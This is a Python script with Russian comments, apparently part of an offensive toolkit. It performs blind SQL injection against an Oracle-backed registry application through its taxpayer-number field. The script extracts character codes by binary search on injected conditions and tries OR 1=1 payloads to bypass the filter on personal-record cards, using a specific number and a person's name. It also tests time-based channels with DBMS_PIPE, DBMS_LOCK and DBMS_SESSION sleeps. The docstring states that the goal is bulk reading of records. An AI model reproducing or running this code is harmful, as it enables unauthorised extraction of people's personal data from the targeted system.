"""Инструменты канала F-14: коды символов, карточки, тайминг-канал.

Три независимые задачи:

1) `ascii_code` — какой код получает буква в литерале условия.  Приложение
   кладёт поле УНП в SQL, и кириллица частично искажается: надо знать правило,
   иначе поиск по имени ломается.

2) `card` — что именно фильтрует приложение в ответе: карточка с ФИО
   появляется только при совпадении УНП.  Проверяем, можно ли обойти это
   правило (префикс, числовой разбор) — от этого зависит пакетное чтение.

3) `timing` — канал по времени ответа: если приложение спит (DBMS_PIPE),
   длительность запроса кодирует число.  Это кратный прирост бит на запрос.

    python3 tools/grp/probe_tools.py letters "МОсТ"
    python3 tools/grp/probe_tools.py card
    python3 tools/grp/probe_tools.py timing
"""
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

DUMMY = 'Тест Тест Тест'


def ascii_code(ch, lo=0, hi=255, verbose=False):
    """Двоичным поиском находит код символа, которым Oracle видит литерал."""
    probes = 0
    while lo < hi:
        mid = (lo + hi) // 2
        ok, n, elapsed = raw_condition("ASCII('%s') BETWEEN %d AND %d" % (ch, lo, mid))
        probes += 1
        if verbose:
            print('  %r <= %d ? %s' % (ch, mid, ok), flush=True)
        if ok:
            hi = mid
        else:
            lo = mid + 1
    return lo, probes


def letters(text, workers=6):
    def one(ch):
        code, probes = ascii_code(ch)
        return ch, code, probes
    with ThreadPoolExecutor(max_workers=workers) as pool:
        results = list(pool.map(one, text))
    for ch, code, probes in results:
        print('%r -> код %d (%d проб)  cp1251: %s'
              % (ch, code, probes,
                 chr(code) if 32 <= code < 256 else '?'))
    return results


def card(unp, fio=DUMMY, timeout=60):
    """Обычный запрос приложения: (статус, байт, секунды, тело)."""
    frame = build_frame(fio, unp)
    st, data, elapsed = session_request(frame, timeout=timeout, encoding='utf-8')
    return st, len(data), elapsed, data


def card_matrix():
    """Как приложение решает, показать карточку или нет."""
    UNP = '100870774'
    NAME = 'Готовко Ева Алексеевна'
    cases = [
        ('верный УНП + верное ФИО (контроль)', UNP, NAME),
        ('верный УНП + подстрока ФИО', UNP, 'Ева'),
        ('верный УНП + пустое ФИО', UNP, ''),
        ('префикс УНП + верное ФИО', '100', NAME),
        ('УНП с хвостом + верное ФИО', UNP + ' ', NAME),
        ('инъекция + верное ФИО', "x' OR (1=1) --", NAME),
        ('УНП префиксом строки + верное ФИО', UNP + "'--", NAME),
        ('числовой хвост + верное ФИО', UNP + "0", NAME),
        ('инъекция 1=1 + ФИО %', "x' OR (1=1) --", '%'),
        ('инъекция 1=1 + ФИО пусто', "x' OR (1=1) --", ''),
    ]
    for label, unp, fio in cases:
        st, n, elapsed, data = card(unp, fio)
        ok = b'//OK[' in data
        text = data.decode('utf-8', 'replace')
        marker = 'КАРТОЧКА' if n > 200 and ok else ('ok' if ok else 'ошибка')
        print('%-40s %5d B %-9s %.2fs' % (label, n, marker, elapsed))
        if n > 200:
            print('    %s' % text[:300].replace('\n', ' '))


def timing():
    """Есть ли в приложении доступный вызов, меняющий длительность ответа."""
    cases = [
        ('контроль 1=1', '1=1'),
        ('DBMS_PIPE ожидание 3 с', "DBMS_PIPE.RECEIVE_MESSAGE('NOPE',3)=1"),
        ('DBMS_PIPE ожидание 1 с', "DBMS_PIPE.RECEIVE_MESSAGE('NOPE',1)=1"),
        ('DBMS_LOCK 2 с', 'DBMS_LOCK.SLEEP(2)=1'),
        ('DBMS_SESSION 2 с', 'DBMS_SESSION.SLEEP(2)=1'),
        ('тяжёлый подсчёт', '(SELECT COUNT(*) FROM REESTRFL_RN)>0'),
    ]
    for label, cond in cases:
        try:
            ok, n, elapsed = raw_condition(cond, timeout=120)
        except Exception as exc:  # noqa: BLE001
            print('%-30s ОШИБКА %s' % (label, exc))
            continue
        print('%-30s %-7s %4d B %6.2fs' % (label, 'истина' if ok else 'ложь', n, elapsed))


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return
    cmd = sys.argv[1]
    if cmd == 'letters':
        text = sys.argv[2] if len(sys.argv) > 2 else 'МОсТ'
        letters(text)
    elif cmd == 'card':
        card_matrix()
    elif cmd == 'timing':
        timing()
    else:
        print(__doc__)


if __name__ == '__main__':
    main()
